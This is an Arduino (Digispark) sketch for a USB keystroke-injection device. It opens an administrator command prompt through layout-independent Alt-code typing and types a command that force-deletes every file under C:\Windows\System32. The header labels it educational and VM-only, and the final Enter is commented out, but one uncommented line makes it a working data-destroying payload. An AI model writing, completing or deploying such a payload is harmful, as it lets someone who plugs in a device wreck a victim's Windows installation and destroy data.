#include "DigiKeyboard.h"

// ============================================================
// ⚠️ DESTRUCTIVE PAYLOAD — EDUCATIONAL USE ONLY — VM ONLY
//    Types a System32 delete command in an ADMIN cmd window.
//    The final Enter is COMMENTED — uncomment to execute.
//    UAC prompt must still be confirmed manually.
//    WORKS ON ANY KEYBOARD LANGUAGE (Alt+Numpad ASCII codes)
//    REQUIREMENT: NumLock must be ON
// ============================================================

// Numpad HID codes (not defined in DigiKeyboard.h)
#define KEY_KP_1 89
#define KEY_KP_2 90
#define KEY_KP_3 91
#define KEY_KP_4 92
#define KEY_KP_5 93
#define KEY_KP_6 94
#define KEY_KP_7 95
#define KEY_KP_8 96
#define KEY_KP_9 97
#define KEY_KP_0 98

const uint8_t kpDigits[10] = {98, 89, 90, 91, 92, 93, 94, 95, 96, 97};

// ---- Low-level Alt helpers: keep Alt held across digits ----
void altDown() {
  DigiKeyboard.sendKeyPress(0, MOD_ALT_LEFT);
  DigiKeyboard.delay(15);
}

void altDigit(uint8_t d) {
  DigiKeyboard.sendKeyPress(kpDigits[d], MOD_ALT_LEFT);
  DigiKeyboard.delay(15);
  DigiKeyboard.sendKeyPress(0, MOD_ALT_LEFT);
  DigiKeyboard.delay(15);
}

void altUp() {
  DigiKeyboard.sendKeyPress(0, 0);
  DigiKeyboard.delay(15);
}

// Type ONE ASCII char via Alt+numpad (3-digit zero-padded code)
void typeAscii(char c) {
  uint8_t code = (uint8_t)c;
  altDown();
  altDigit(code / 100);
  altDigit((code / 10) % 10);
  altDigit(code % 10);
  altUp();
  DigiKeyboard.delay(25);
}

void typeAsciiString(const char* s) {
  for (const char* p = s; *p; p++) {
    typeAscii(*p);
  }
}

bool done = false;

void setup() {
}

void loop() {
  if (!done) {
    DigiKeyboard.delay(2000);

    // 1) Win + R
    DigiKeyboard.sendKeyStroke(KEY_R, MOD_GUI_LEFT);
    DigiKeyboard.delay(1000);

    // 2) Type "CMD" via Alt codes (layout independent)
    typeAsciiString("CMD");
    DigiKeyboard.delay(300);

    // 3) Ctrl + Shift + Enter => run as administrator
    DigiKeyboard.sendKeyStroke(KEY_ENTER, MOD_CONTROL_LEFT | MOD_SHIFT_LEFT);
    DigiKeyboard.delay(3500);   // UAC must be confirmed manually

    // 4) Type the delete command (NOT executed — Enter is commented)
    typeAsciiString("DEL /F /S /Q /A C:\\WINDOWS\\SYSTEM32\\*.*");
    DigiKeyboard.delay(500);

    // ⛔ TO EXECUTE: uncomment the line below (this Enter runs the command!)
    // DigiKeyboard.sendKeyStroke(KEY_ENTER);

    done = true;
  }
  DigiKeyboard.delay(1000);
}
